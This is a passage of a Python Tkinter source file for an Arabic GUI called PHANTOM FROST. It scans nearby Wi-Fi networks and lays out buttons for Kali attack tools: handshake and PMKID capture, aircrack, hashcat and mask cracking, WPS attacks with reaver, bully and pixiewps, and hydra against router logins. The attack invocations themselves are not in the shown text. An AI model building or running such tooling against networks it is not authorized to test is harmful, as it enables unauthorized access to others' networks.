# -*- coding: utf-8 -*-
"""PHANTOM FROST — واجهة عربية متصلة بأدوات Kali الحقيقية وفحص ويندوز/لينكس."""
import glob
import gzip
import os
import random
import re
import shutil
import subprocess
import sys
import threading
import time
import tkinter as tk
from dataclasses import dataclass
from datetime import datetime
from tkinter import font as tkfont
from tkinter import ttk


NIGHT = {
    "background": "#081313",
    "surface": "#101E1D",
    "inset": "#091716",
    "raised": "#172C28",
    "line": "#2B4840",
    "text": "#E9F6EF",
    "muted": "#A1BDB0",
    "disabled": "#7A968A",
    "accent": "#CBFE61",
    "accent_hover": "#E5FFA0",
    "accent_ink": "#172410",
    "selected": "#2A4838",
    "success": "#A5F2C6",
    "error": "#FF9B91",
    "grid": "#102622",
}
DAY = {
    "background": "#ECF1EA",
    "surface": "#FCFDF9",
    "inset": "#F3F7EE",
    "raised": "#E4EDE0",
    "line": "#BDCFC0",
    "text": "#142A25",
    "muted": "#48655A",
    "disabled": "#65796D",
    "accent": "#25614D",
    "accent_hover": "#174536",
    "accent_ink": "#F9FFF7",
    "selected": "#D7EAD5",
    "success": "#236947",
    "error": "#A12D3C",
    "grid": "#E0EBDB",
}
SIZES = {
    "window": "1380x930",
    "minimum": (1080, 740),
    "margin": 25,
    "gap": 15,
    "padding": 15,
    "row": 32,
}
TYPE = {"small": 9, "body": 11, "section": 15, "title": 27, "brand": 18}
FONTS = {
    "arabic": ("Cairo", "Noto Sans Arabic", "Tajawal", "Segoe UI", "Tahoma", "Arial"),
    "mono": ("JetBrains Mono", "Cascadia Mono", "Consolas", "Courier New"),
}

CAPTURE_PREFIX = "/tmp/phantom_capture"
PMKID_PCAP = "/tmp/phantom_pmkid.pcapng"
PMKID_HASH = "/tmp/phantom_pmkid.22000"
HASH_FILE = "/tmp/phantom_hash.22000"
MASK_FILE = "/tmp/phantom_mask.txt"
MON_IFACE = "wlan0mon"


@dataclass(frozen=True)
class Network:
    ssid: str
    bssid: str
    channel: int
    dbm: int
    auth: str

    @property
    def band(self):
        return "2.4 GHz" if self.channel <= 14 else "5 GHz"

    @property
    def quality(self):
        if self.dbm >= -55:
            return "قوية"
        if self.dbm >= -70:
            return "متوسطة"
        return "ضعيفة"


@dataclass(frozen=True)
class Action:
    label: str
    completion: str
    delay: int = 1100


GROUPS = (
    ("الالتقاط", (
        ("handshake", Action("التقط handshake", "تم التقاط handshake", 2000)),
        ("pmkid", Action("التقط PMKID", "تم التقاط PMKID")),
    )),
    ("الكسر", (
        ("aircrack", Action("aircrack (rockyou)", "اكتمل aircrack")),
        ("hashcat", Action("hashcat (GPU)", "اكتمل hashcat")),
        ("mask", Action("هجوم القناع", "اكتمل هجوم القناع")),
    )),
    ("WPS", (
        ("reaver", Action("reaver", "اكتمل reaver")),
        ("bully", Action("bully", "اكتمل bully")),
        ("pixiewps", Action("pixiewps", "اكتمل pixiewps")),
    )),
    ("أخرى", (
        ("router", Action("لوحة تحكم الراوتر (hydra)", "اكتمل hydra")),
    )),
)
ACTIONS = {key: action for _, group in GROUPS for key, action in group}
ACTIONS["custom"] = Action("اكسر بالقائمة", "اكتمل الكسر بالقائمة")

SSIDS = (
    "مقهى_Nova", "Home_5G", "دار_النخيل", "OrchidMesh",
    "استوديو_7", "Workshop_IoT", "ضيوف_Loft", "Pixel-Hotspot",
    "واحة_5G", "Cedar_Fiber", "Northpoint", "شقة_204",
)


def sample_networks():
    networks = []
    for name in random.sample(SSIDS, random.randint(10, 12)):
        bytes_ = [2, *(random.randrange(256) for _ in range(5))]
        networks.append(Network(
            name, ":".join(f"{byte:02X}" for byte in bytes_),
            random.choice((1, 6, 11, 36, 40, 44, 48, 149, 153, 157, 161)),
            random.randint(-88, -40),
            random.choice(("WPA2", "WPA3", "مفتوح")),
        ))
    return sorted(networks, key=lambda network: network.dbm, reverse=True)


def rtl(text):
    return "\u200f" + text


def _sh(cmd, timeout=25):
    try:
        result = subprocess.run(
            cmd, capture_output=True, text=True, encoding="utf-8",
            errors="replace", timeout=timeout,
        )
        return result.stdout, result.stderr, result.returncode
    except FileNotFoundError as exc:
        return "", str(exc), 127
    except subprocess.TimeoutExpired as exc:
        return "", str(exc), 124
    except Exception as exc:
        return "", str(exc), 1


def _ensure_rockyou():
    gz = "/usr/share/wordlists/rockyou.txt.gz"
    txt = "/usr/share/wordlists/rockyou.txt"
    if not os.path.exists(txt) and os.path.exists(gz):
        try:
            with gzip.open(gz, "rb") as src, open(txt, "wb") as dst:
                shutil.copyfileobj(src, dst)
        except Exception:
            pass
    return txt


def _scan_windows_netsh():
    output, _, code = _sh(["netsh", "wlan", "show", "networks", "mode=bssid"])
    if code != 0 or not output.strip():
        return []

    networks = []
    ssid = None
    auth = ""
    bssid = None
    signal = 0
    channel = 0

    def flush():
        nonlocal bssid, signal, channel
        if ssid and bssid and channel:
            auth_raw = (auth or "").lower()
            if "wpa3" in auth_raw:
                auth_label = "WPA3"
            elif "wpa2" in auth_raw:
                auth_label = "WPA2"
            elif "wpa" in auth_raw:
                auth_label = "WPA"
            elif "wep" in auth_raw:
                auth_label = "WEP"
            else:
                auth_label = "مفتوح"
            networks.append(Network(
                ssid=ssid, bssid=bssid.upper(),
                channel=channel, dbm=round(-100 + signal * 0.6),
                auth=auth_label,
            ))
        bssid = None
        signal = 0
        channel = 0

    for raw_line in output.splitlines():
        line = raw_line.strip()
        ssid_match = re.match(r"^SSID\s+\d+\s*:\s*(.*)$", line)
        if ssid_match:
            flush()
            value = ssid_match.group(1).strip()
            ssid = value if value else None
            auth = ""
            continue
        if ssid is None:
            continue
        auth_match = re.match(r"^Authentication\s*:\s*(.*)$", line)
        if auth_match:
            auth = auth_match.group(1).strip()
            continue
        bssid_match = re.match(r"^BSSID\s+\d+\s*:\s*([0-9A-Fa-f:]{17})", line)
        if bssid_match:
            flush()
            bssid = bssid_match.group(1)
            continue
        if bssid is None:
            continue
        signal_match = re.match(r"^Signal\s*:\s*(\d+)%", line)
        if signal_match:
            signal = int(signal_match.group(1))
            continue
        channel_match = re.match(r"^Channel\s*:\s*(\d+)", line)
        if channel_match:
            channel = int(channel_match.group(1))
            continue

    flush()
    return networks


def _scan_linux_nmcli():
    for cmd in (
        ["nmcli", "-t", "--escape", "yes", "-f", "SSID,BSSID,CHAN,SIGNAL,SECURITY",
         "dev", "wifi", "list", "--rescan", "yes"],
        ["nmcli", "-t", "-f", "SSID,BSSID,CHAN,SIGNAL,SECURITY", "dev", "wifi", "list"],
    ):
        output, _, code = _sh(cmd)
        if code != 0 or not output.strip():
            continue
        networks = []
        for line in output.splitlines():
            fields = [""]
            escaped = False
            for char in line:
                if escaped:
                    fields[-1] += char
                    escaped = False
                elif char == "\\":
                    escaped = True
                elif char == ":":
                    fields.append("")
                else:
                    fields[-1] += char
            if escaped or len(fields) != 5:
                continue
            ssid, bssid, chan_text, signal_text, security = fields
            if not re.fullmatch(r"(?:[0-9A-Fa-f]{2}:){5}[0-9A-Fa-f]{2}", bssid):
                continue
            try:
                channel = int(chan_text)
                signal = int(signal_text)
            except ValueError:
                continue
            if channel <= 0 or not 0 <= signal <= 100:
                continue
            networks.append(Network(
                ssid=ssid if ssid not in ("", "--") else "<مخفي>",
                bssid=bssid.upper(), channel=channel,
                dbm=round(-100 + signal * 0.6),
                auth=security.strip().upper() or "مفتوح",
            ))
        if networks:
            return networks
    return []


def _freq_to_channel(freq):
    if freq == 2484:
        return 14
    if 2412 <= freq <= 2472:
        return (freq - 2407) // 5
    if 5005 <= freq <= 5895:
        return (freq - 5000) // 5
    if freq == 5935:
        return 2
    if 5955 <= freq <= 7115:
        return (freq - 5950) // 5
    return None


def _linux_iface():
    output, _, code = _sh(["iw", "dev"])
    if code == 0:
        interfaces = re.split(r"(?m)^\s*Interface\s+([\w.-]+)[ \t]*$", output)
        for name, details in zip(interfaces[1::2], interfaces[2::2]):
            if re.search(r"(?m)^\s*type\s+managed\s*$", details):
                return name
    output, _, code = _sh(["iwconfig"])
    if code == 0:
        interfaces = re.split(r"(?m)^([\w.-]+)[ \t]+IEEE\b", output)
        for name, details in zip(interfaces[1::2], interfaces[2::2]):
            if re.search(r"\bMode:Managed\b", details, re.IGNORECASE):
                return name
    output, _, code = _sh(["nmcli", "-t", "-f", "DEVICE,TYPE", "device"])
    if code == 0:
        for line in output.splitlines():
            parts = line.split(":")
            if len(parts) >= 2 and parts[1] == "wifi":
                return parts[0]
    return None


def _scan_linux_iw(iface):
    for cmd in (["iw", "dev", iface, "scan"], ["sudo", "-n", "iw", "dev", iface, "scan"]):
        output, _, code = _sh(cmd)
        if code != 0 or not output.strip():
            continue
        blocks = re.split(r"(?m)^BSS ((?:[0-9A-Fa-f]{2}:){5}[0-9A-Fa-f]{2})\b", output)
        networks = []
        for bssid, block in zip(blocks[1::2], blocks[2::2]):
            signal = re.search(r"(?m)^[ \t]*signal:[ \t]*(-?\d+(?:\.\d+)?)", block)
            frequency = re.search(r"(?m)^[ \t]*freq:[ \t]*(\d+)", block)
            name = re.search(r"(?m)^[ \t]*SSID:[ \t]?([^\r\n]*)", block)
            if not signal or not frequency:
                continue
            channel = _freq_to_channel(int(frequency[1]))
            if channel is None:
                continue
            if re.search(r"(?im)^[ \t]*\*[ \t]*Authentication suites:[^\r\n]*\bSAE\b", block):
                auth = "WPA3"
            elif re.search(r"(?m)^[ \t]*RSN:", block):
                auth = "WPA2"
            elif re.search(r"(?m)^[ \t]*WPA:", block):
                auth = "WPA"
            elif re.search(r"(?im)^[ \t]*capability:[^\r\n]*\bPrivacy\b", block):
                auth = "WEP"
            else:
                auth = "مفتوح"
            networks.append(Network(
                ssid=name[1] if name and name[1] else "<مخفي>",
                bssid=bssid.upper(), channel=channel,
                dbm=round(float(signal[1])), auth=auth,
            ))
        if networks:
            return networks
    return []


def _scan_linux_iwlist(iface):
    output, _, code = _sh(["iwlist", iface, "scan"])
    if code != 0 or not output.strip():
        return []
    cells = re.split(
        r"(?m)^\s*Cell\s+\d+\s+-\s+Address:\s*((?:[0-9A-Fa-f]{2}:){5}[0-9A-Fa-f]{2})", output,
    )
    networks = []
    for bssid, block in zip(cells[1::2], cells[2::2]):
        essid = re.search(r"ESSID:\"([^\"]*)\"", block)
        channel_match = re.search(r"Channel:(\d+)", block)
        freq_match = re.search(r"Frequency:(\d+\.\d+)\s*GHz", block)
        quality = re.search(r"Quality=(\d+)/(\d+)", block)
        signal = re.search(r"Signal level=(-?\d+)\s*dBm", block)
        channel = int(channel_match[1]) if channel_match else None
        if channel is None and freq_match:
            channel = _freq_to_channel(round(float(freq_match[1]) * 1000))
        if channel is None:
            continue
        if signal:
            dbm = int(signal[1])
        elif quality:
            ratio = int(quality[1]) / max(1, int(quality[2]))
            dbm = round(-100 + ratio * 60)
        else:
            dbm = -70
        upper = block.upper()
        if "WPA3" in upper or "SAE" in upper:
            auth = "WPA3"
        elif "WPA2" in upper:
            auth = "WPA2"
        elif "WPA" in upper:
            auth = "WPA"
        elif "WEP" in upper:
            auth = "WEP"
        else:
            auth = "مفتوح"
        networks.append(Network(
            ssid=essid[1] if essid and essid[1] else "<مخفي>",
            bssid=bssid.upper(), channel=channel, dbm=dbm, auth=auth,
        ))
    return networks


def detect_platform():
    if sys.platform.startswith("win"):
        return "windows"
    if sys.platform.startswith("linux"):
        return "linux"
    return "unknown"


def real_networks():
    platform = detect_platform()
    if platform == "windows":
        networks = _scan_windows_netsh()
        if networks:
            return sorted(networks, key=lambda n: n.dbm, reverse=True), "تم الفحص عبر netsh"
        return sample_networks(), "netsh ما رجّع شبكات — تأكد أن خدمة WLAN شغالة"
    if platform == "linux":
        networks = _scan_linux_nmcli()
        if networks:
            return sorted(networks, key=lambda n: n.dbm, reverse=True), "تم الفحص عبر nmcli"
        iface = _linux_iface()
        if iface:
            networks = _scan_linux_iw(iface)
            if networks:
                return sorted(networks, key=lambda n: n.dbm, reverse=True), f"تم الفحص عبر iw ({iface})"
            networks = _scan_linux_iwlist(iface)
            if networks:
                return sorted(networks, key=lambda n: n.dbm, reverse=True), f"تم الفحص عبر iwlist ({iface})"
        return sample_networks(), "nmcli/iw ما رجّعوا شبكات — جرّب sudo"
    return sample_networks(), "عرض تجريبي"


class Theme:
    def __init__(self, root):
        self.colors = NIGHT.copy()
        self.daylight = False
        self.sizes = SIZES
        families = {name.casefold(): name for name in tkfont.families(root)}
        fallbacks = {"arabic": "TkDefaultFont", "mono": "TkFixedFont"}
        self.families = {
            role: next(
                (families[name.casefold()] for name in chain if name.casefold() in families),
                tkfont.nametofont(fallbacks[role]).actual("family"),
            )
            for role, chain in FONTS.items()
        }
        self._configure_widgets(root)

    def font(self, size="body", *, mono=False, bold=False):
        role = "mono" if mono else "arabic"
        return self.families[role], TYPE[size], "bold" if bold else "normal"

    def switch(self, root):
        old = self.colors.copy()
        self.daylight = not self.daylight
        self.colors.update(DAY if self.daylight else NIGHT)
        replacements = {value: self.colors[key] for key, value in old.items()}
        self._configure_widgets(root)
        return replacements

    def _configure_widgets(self, root):
        c = self.colors
        style = ttk.Style(root)
        style.theme_use("clam")
        style.configure(
            "Frost.Treeview", background=c["inset"], fieldbackground=c["inset"],
            foreground=c["text"], borderwidth=0, rowheight=self.sizes["row"],
            font=self.font(),
        )
        style.map(
            "Frost.Treeview",
            background=[("selected", c["selected"])],
            foreground=[("selected", c["text"])],
        )
        style.configure(
            "Frost.Treeview.Heading", background=c["raised"], foreground=c["muted"],
            relief="flat", font=self.font("small", bold=True), padding=(8, 7),
        )
        style.map("Frost.Treeview.Heading", background=[("active", c["raised"])])
        style.configure(
            "Frost.Vertical.TScrollbar", background=c["raised"],
            troughcolor=c["inset"], bordercolor=c["inset"],
            arrowcolor=c["muted"], lightcolor=c["raised"], darkcolor=c["raised"],
        )


class FrostButton(tk.Button):
    def __init__(self, parent, theme, label, command, variant="normal"):
        self.theme = theme
        self.variant = variant
        self.hovered = False
        self.focused = False
        c = theme.colors
        super().__init__(
            parent, text=rtl(label), command=command, anchor="e", justify="right",
            font=theme.font("small", bold=True), relief="flat", bd=0,
            padx=12, pady=4, highlightthickness=1, takefocus=True,
            disabledforeground=c["disabled"],
        )
        self.bind("<Enter>", lambda event: self._pointer(True))
        self.bind("<Leave>", lambda event: self._pointer(False))
        self.bind("<FocusIn>", lambda event: self._focus(True))
        self.bind("<FocusOut>", lambda event: self._focus(False))
        self.bind("<Return>", self._invoke)
        self._paint()

    def enable(self, enabled):
        self.configure(state="normal" if enabled else "disabled", takefocus=enabled)
        self._paint()

    def _invoke(self, _event):
        self.invoke()
        return "break"

    def _pointer(self, inside):
        self.hovered = inside
        self._paint()

    def _focus(self, focused):
        self.focused = focused
        self._paint()

    def _paint(self):
        c = self.theme.colors
        enabled = self.cget("state") != "disabled"
        if enabled and self.variant == "primary":
            fill = c["accent_hover"] if self.hovered else c["accent"]
            text = c["accent_ink"]
        else:
            fill = c["selected"] if enabled and self.hovered else c["raised"]
            text = c["error"] if self.variant == "stop" else c["text"]
        if not enabled:
            fill = c["inset"]
        self.configure(
            bg=fill, fg=text, activebackground=fill, activeforeground=text,
            highlightbackground=c["accent"] if self.hovered and enabled else c["line"],
            highlightcolor=c["accent_hover"] if self.focused else c["line"],
            cursor="hand2" if enabled else "",
        )


class SignalChart(tk.Canvas):
    def __init__(self, parent, theme):
        super().__init__(parent, height=184, width=440, bg=theme.colors["inset"],
                         bd=0, highlightthickness=0)
        self.theme = theme
        self.networks = []
        self.selected = None
        self.channel_view = False
        self.bind("<Configure>", self.redraw)

    def set_data(self, networks, selected):
        self.networks = networks
        self.selected = selected
        self.redraw()

    def toggle_view(self):
        self.channel_view = not self.channel_view
        self.redraw()

    def redraw(self, _event=None):
        self.delete("all")
        c = self.theme.colors
        width, height = self.winfo_width(), self.winfo_height()
        if width < 80 or height < 80:
            return
        heading = "عدد الشبكات المكتشفة لكل قناة" if self.channel_view else "قوة الإشارة حسب القناة · RSSI"
        self.create_text(width - 14, 11, text=heading, anchor="ne", fill=c["text"],
                         font=self.theme.font("small", bold=True))
        channels = sorted({network.channel for network in self.networks})
        if not channels:
            return
        left, right, top, bottom = 40, width - 15, 43, height - 30
        slot = (right - left) / len(channels)
        selected_channel = self.networks[self.selected].channel if self.selected is not None else None
        labels = self.theme.font("small", mono=True)
        positions = {}
        for index, channel in enumerate(channels):
            x = left + slot * (index + 0.5)
            positions[channel] = x
            color = c["accent"] if channel == selected_channel else c["muted"]
            color_band = c["selected"] if channel == selected_channel else c["grid"]
            self.create_line(x, top, x, bottom, fill=color_band,
                             width=2 if channel == selected_channel else 1)
            self.create_text(x, bottom + 12, text=str(channel), fill=color, font=labels)
        self.create_line(left, bottom, right, bottom, fill=c["line"])
        if self.channel_view:
            self._draw_counts(positions, top, bottom, slot, selected_channel)
        else:
            self._draw_rssi(positions, left, right, top, bottom, slot)

    def _draw_rssi(self, positions, left, right, top, bottom, slot):
        c = self.theme.colors
        labels = self.theme.font("small", mono=True)

        def signal_y(dbm):
            return bottom - (dbm + 100) * (bottom - top) / 60

        for dbm in (-100, -80, -60, -40):
            y = signal_y(dbm)
            self.create_line(left, y, right, y, fill=c["line"])
            self.create_text(left - 7, y, text=str(dbm), anchor="e", fill=c["muted"], font=labels)
        groups = {}
        for index, network in enumerate(self.networks):
            groups.setdefault(network.channel, []).append((index, network.dbm))
        markers = []
        for channel, group in groups.items():
            spread = min(7, slot / (len(group) + 1))
            for order, (index, dbm) in enumerate(group):
                x = positions[channel] + (order - (len(group) - 1) / 2) * spread
                markers.append((index == self.selected, x, signal_y(dbm), dbm))
        for selected, x, y, dbm in sorted(markers, key=lambda marker: marker[0]):
            size = 4 if selected else 2
            color = c["accent"] if selected else c["muted"]
            if selected:
                self.create_oval(x - 8, y - 8, x + 8, y + 8, width=1, outline=color)
                self.create_text(x, y - 12, text=f"{dbm} dBm", fill=color, anchor="s", font=labels)
            self.create_oval(x - size, y - size, x + size, y + size, fill=color, outline="")

    def _draw_counts(self, positions, top, bottom, slot, selected_channel):
        c = self.theme.colors
        counts = dict.fromkeys(positions, 0)
        for network in self.networks:
            counts[network.channel] += 1
        peak = max(counts.values())
        for channel, count in counts.items():
            x = positions[channel]
            y = bottom - (bottom - top) * count / peak
            color = c["accent"] if channel == selected_channel else c["muted"]
            width = min(20, slot * 0.28)
            self.create_rectangle(x - width, y, x + width, bottom, fill=color, outline="")
            self.create_text(x, y - 8, text=str(count), fill=c["text"],
                             font=self.theme.font("small", mono=True))


class PhantomFrost:
    def __init__(self, root):
        self.root = root
        self.theme = Theme(root)
        self.c = self.theme.colors
        self.networks = sample_networks()
        self.target = None
        self.busy = False
        self.attempts = 0
        self.last_scan = None
        self.jobs = set()
        self.clock_job = None
        self.progress_job = None
        self.action_buttons = {}
        self.sort_field = "dbm"
        self.sort_descending = True
        self.search = tk.StringVar(root)
        self.band_filter = tk.StringVar(root, value="all")
        self.active_proc = None
        self.active_thread = None
        self.stop_event = threading.Event()
        self.ui_queue = []
        self.ui_lock = threading.Lock()

        root.title("PHANTOM FROST")
        root.geometry(SIZES["window"])
        root.minsize(*SIZES["minimum"])
        root.configure(bg=self.c["background"])
        root.protocol("WM_DELETE_WINDOW", self._close)

        self._build()
        self.search.trace_add("write", self._filter_changed)
        self._populate()
        self._set_status("جاهز")
        self._update_controls()
        self._tick_clock()
        self._drain_ui_queue()
        self._log("PHANTOM FROST جاهز — جاري الفحص التلقائي...", "success")
        self.root.after(400, self._scan)

    def _label(self, parent, text="", *, size="body", color="text", bg="surface",
               mono=False, bold=False):
        return tk.Label(
            parent, text=text if mono else rtl(text), bg=self.c[bg], fg=self.c[color],
            font=self.theme.font(size, mono=mono, bold=bold), anchor="e", justify="right",
            bd=0,
        )

    def _panel(self, parent):
        return tk.Frame(parent, bg=self.c["surface"], highlightthickness=1,
                        highlightbackground=self.c["line"])

    def _build(self):
        self.root.grid_columnconfigure(0, weight=1)
        self.root.grid_rowconfigure(2, weight=1)
        margin = SIZES["margin"]
        self._build_header(margin)
        self._build_summary(margin)

        body = tk.Frame(self.root, bg=self.c["background"])
        body.grid(row=2, column=0, sticky="nsew", padx=margin, pady=(SIZES["gap"], 0))
        body.grid_columnconfigure(1, weight=1)
        body.grid_rowconfigure(0, weight=1)

        actions = self._panel(body)
        actions.grid(row=0, column=0, sticky="ns", padx=(0, SIZES["gap"]))
        self._build_actions(actions)

        workspace = self._panel(body)
        workspace.grid(row=0, column=1, sticky="nsew")
        workspace.grid_columnconfigure(0, weight=1)
        workspace.grid_rowconfigure(2, weight=2)
        workspace.grid_rowconfigure(4, weight=4)
        self._build_networks(workspace)
        self._build_console(workspace)
        self._build_result(workspace)

        footer = tk.Frame(self.root, bg=self.c["background"])
        footer.grid(row=3, column=0, sticky="ew", padx=margin, pady=(9, 12))
        self.clock = self._label(footer, bg="background", color="muted", mono=True)
        self.clock.pack(side="left")
        self.metrics = self._label(footer, bg="background", color="muted", size="small")
        self.metrics.pack(side="right")

    def _build_header(self, margin):
        header = tk.Frame(self.root, bg=self.c["background"])
        header.grid(row=0, column=0, sticky="ew", padx=margin, pady=(12, 10))

        mark = tk.Canvas(header, width=42, height=36, bg=self.c["background"],
                         bd=0, highlightthickness=0)
        self.mark = mark
        mark.pack(side="right")
        mark.create_polygon(20, 1, 39, 18, 20, 35, 1, 18, fill=self.c["accent"],
                            outline="", tags="shell")
        mark.create_polygon(20, 9, 30, 18, 20, 27, 10, 18,
                            fill=self.c["background"], outline="", tags="center")
        mark.create_rectangle(18, 16, 22, 20, fill=self.c["accent"], outline="", tags="shell")
        brand = self._label(header, "PHANTOM FROST", size="brand", bg="background",
                            mono=True, bold=True)
        brand.pack(side="right", padx=(10, 8))
        self.status = self._label(header, color="accent", bg="raised", bold=True)
        self.status.configure(padx=14, pady=3)
        self.status.pack(side="left")
        self._label(header, "واجهة وايفاي", bg="background", color="muted",
                    size="small").pack(side="left", padx=12)
        self.theme_button = FrostButton(header, self.theme, "☀  الوضع النهاري", self._switch_theme)
        self.theme_button.pack(side="left")

    def _build_summary(self, margin):
        summary = self._panel(self.root)
        summary.grid(row=1, column=0, sticky="ew", padx=margin)
        summary.grid_columnconfigure(0, weight=1)
        summary.grid_columnconfigure(1, weight=2)
        summary.grid_rowconfigure(0, weight=1)

        self.trace = SignalChart(summary, self.theme)
        self.trace.grid(row=0, column=0, sticky="nsew", padx=(0, 1))
        accent_line = tk.Frame(summary, width=3, bg=self.c["accent"])
        accent_line.grid(row=0, column=2, sticky="ns")

        summary_text = tk.Frame(summary, bg=self.c["surface"])
        summary_text.grid(row=0, column=1, sticky="nsew", padx=24, pady=16)
        self._label(summary_text, "الشبكة المحددة", color="accent", size="small",
                    bold=True).pack(fill="x", pady=(3, 5))
        self.target_name = self._label(summary_text, size="title", bold=True)
        self.target_name.pack(fill="x")
        self.target_detail = self._label(summary_text, color="muted", mono=True, size="small")
        self.target_detail.pack(fill="x", pady=(4, 9))
        self.target_signal = self._label(summary_text, color="accent", size="body", bold=True)
        self.target_signal.pack(fill="x")
        self.view_button = FrostButton(
            summary_text, self.theme, "عرض القنوات", self._switch_signal_view,
        )
        self.view_button.pack(anchor="e", pady=(8, 0))

    def _switch_signal_view(self):
        self.trace.toggle_view()
        self.view_button.configure(text=rtl("عرض قوة الإشارة" if self.trace.channel_view else "عرض القنوات"))

    def _switch_theme(self):
        replacements = self.theme.switch(self.root)

        def repaint(widget):
            changes = {}
            for option in (
                "bg", "fg", "highlightbackground", "highlightcolor", "insertbackground",
                "selectbackground", "selectforeground", "disabledbackground",
                "disabledforeground", "activebackground", "activeforeground", "readonlybackground",
            ):
                if option in widget.keys():
                    current = widget.cget(option)
                    if current in replacements:
                        changes[option] = replacements[current]
            if changes:
                widget.configure(**changes)
            if isinstance(widget, FrostButton):
                widget._paint()
            for child in widget.winfo_children():
                repaint(child)

        repaint(self.root)
        self.table.tag_configure("alternate", background=self.c["surface"])
        self.table.tag_configure("strong", foreground=self.c["accent"])
        self.activity.itemconfigure(self.activity_fill, fill=self.c["accent"])
        for tag in ("muted", "accent", "success", "error"):
            self.console.tag_configure(tag, foreground=self.c[tag])
        self.mark.itemconfigure("shell", fill=self.c["accent"])
        self.mark.itemconfigure("center", fill=self.c["background"])
        self.trace.redraw()
        label = "☾  الوضع الليلي" if self.theme.daylight else "☀  الوضع النهاري"
        self.theme_button.configure(text=rtl(label))

    def _build_actions(self, panel):
        panel.grid_columnconfigure(0, weight=1)
        pad = SIZES["padding"]
        self._label(panel, "الأدوات", size="section", bold=True).grid(
            row=0, column=0, sticky="ew", padx=pad, pady=(9, 4),
        )
        panel.grid_rowconfigure(1, weight=1)
        viewport = tk.Canvas(panel, bg=self.c["surface"], height=1, bd=0,
                             highlightthickness=0)
        viewport.grid(row=1, column=0, sticky="nsew", padx=(0, 4))
        scrollbar = ttk.Scrollbar(panel, orient="vertical", command=viewport.yview,
                                  style="Frost.Vertical.TScrollbar")
        scrollbar.grid(row=1, column=1, sticky="ns")
        viewport.configure(yscrollcommand=scrollbar.set)
        content = tk.Frame(viewport, bg=self.c["surface"])
        content.grid_columnconfigure(0, weight=1)
        window = viewport.create_window(0, 0, anchor="nw", window=content)
        viewport.bind("<Configure>", lambda event: viewport.itemconfigure(window, width=event.width))

        def resize_content(_event):
            viewport.configure(scrollregion=viewport.bbox("all"))
            if viewport.winfo_reqwidth() != content.winfo_reqwidth():
                viewport.configure(width=content.winfo_reqwidth())

        def scroll_tools(event):
            viewport.yview_scroll(-1 if event.delta > 0 else 1, "units")
            return "break"

        content.bind("<Configure>", resize_content)
        viewport.bind("<MouseWheel>", scroll_tools)
        row = 0
        for group_name, group in GROUPS:
            title_bar = tk.Frame(content, bg=self.c["surface"])
            title_bar.grid(row=row, column=0, sticky="ew", padx=pad, pady=(5, 2))
            self._label(title_bar, group_name, color="accent", size="small", bold=True).pack(
                side="right", padx=(8, 0),
            )
            tk.Frame(title_bar, bg=self.c["line"], height=1).pack(
                side="left", fill="x", expand=True,
            )
            row += 1
            group_frame = tk.Frame(content, bg=self.c["surface"])
            group_frame.grid(row=row, column=0, sticky="ew", padx=pad)
            group_frame.grid_columnconfigure((0, 1), weight=1, uniform="action")
            for index, (key, action) in enumerate(group):
                self._add_action_button(
                    group_frame, key, action.label, index // 2, 1 - index % 2,
                    columnspan=2 if len(group) == 1 else 1,
                )
            row += 1

        custom = tk.Frame(content, bg=self.c["surface"])
        custom.grid(row=row, column=0, sticky="ew", padx=pad, pady=(6, 2))
        custom.grid_columnconfigure(0, weight=1)
        self._label(custom, "مسار قائمة مخصصة", color="muted", size="small").grid(
            row=0, column=0, columnspan=2, sticky="ew",
        )
        self.path = tk.Entry(
            custom, width=12, justify="right", font=self.theme.font("small"),
            bg=self.c["inset"], fg=self.c["text"], insertbackground=self.c["accent"],
            relief="flat", highlightthickness=1, highlightbackground=self.c["line"],
            highlightcolor=self.c["accent"], disabledbackground=self.c["inset"],
            disabledforeground=self.c["disabled"],
        )
        self.path.grid(row=1, column=0, sticky="nsew", padx=(0, 4), pady=2)
        self.path.bind("<Return>", lambda event: self._run_action("custom"))
        self._add_action_button(custom, "custom", ACTIONS["custom"].label, 1, 1)
        self.stop_button = FrostButton(panel, self.theme, "■  إيقاف", self._stop, "stop")
        self.stop_button.grid(row=2, column=0, columnspan=2, sticky="ew", padx=pad, pady=(6, 9))

        def bind_scroll(widget):
            widget.bind("<MouseWheel>", scroll_tools)
            for child in widget.winfo_children():
                bind_scroll(child)

        bind_scroll(content)

    def _add_action_button(self, parent, key, label, row, column, *, columnspan=1):
        button = FrostButton(parent, self.theme, label, lambda: self._run_action(key))
        column = 0 if columnspan == 2 else column
        button.grid(row=row, column=column, columnspan=columnspan, sticky="ew", padx=2, pady=2)
        self.action_buttons[key] = button

    def _build_networks(self, panel):
        pad = SIZES["padding"]
        header = tk.Frame(panel, bg=self.c["surface"])
        header.grid(row=0, column=0, sticky="ew", padx=pad, pady=(9, 8))
        self._label(header, "الشبكات", bold=True, size="section").pack(side="right")
        self.network_count = self._label(header, color="accent", bg="raised", mono=True,
                                         size="small", bold=True)
        self.network_count.configure(padx=7, pady=2)
        self.network_count.pack(side="right", padx=8)
        self.scan_button = FrostButton(header, self.theme, "فحص الشبكات", self._scan, "primary")
        self.scan_button.pack(side="left")
        self.wps_button = FrostButton(header, self.theme, "فحص WPS", lambda: self._scan(True))
        self.wps_button.pack(side="left", padx=7)

        filters = tk.Frame(panel, bg=self.c["surface"])
        filters.grid(row=1, column=0, sticky="ew", padx=pad, pady=(0, 7))
        self._label(filters, "بحث بالاسم أو BSSID", size="small", color="muted").pack(
            side="right", padx=(6, 0),
        )
        self.search_entry = tk.Entry(
            filters, textvariable=self.search, justify="right", width=16,
            font=self.theme.font("small"), bg=self.c["inset"], fg=self.c["text"],
            relief="flat", highlightthickness=1, highlightbackground=self.c["line"],
            highlightcolor=self.c["accent"], insertbackground=self.c["accent"],
            disabledbackground=self.c["inset"], disabledforeground=self.c["disabled"],
        )
        self.search_entry.pack(side="right", fill="x", expand=True, ipady=4)
        self.search_entry.bind("<Escape>", lambda event: self.search.set(""))
        self.band_buttons = {}
        for band, label in (("5 GHz", "5 GHz"), ("2.4 GHz", "2.4 GHz"), ("all", "الكل")):
            button = FrostButton(filters, self.theme, label, lambda value=band: self._set_band(value))
            button.pack(side="left", padx=(0, 4))
            self.band_buttons[band] = button

        table_area = tk.Frame(panel, bg=self.c["inset"])
        table_area.grid(row=2, column=0, sticky="nsew", padx=pad)
        table_area.grid_rowconfigure(0, weight=1)
        table_area.grid_columnconfigure(1, weight=1)

        fields = (
            ("auth", "التوثيق", 70), ("dbm", "الإشارة", 100), ("band", "النطاق", 78),
            ("channel", "القناة", 53), ("bssid", "BSSID", 130),
            ("ssid", "SSID", 127),
        )
        self.table = ttk.Treeview(
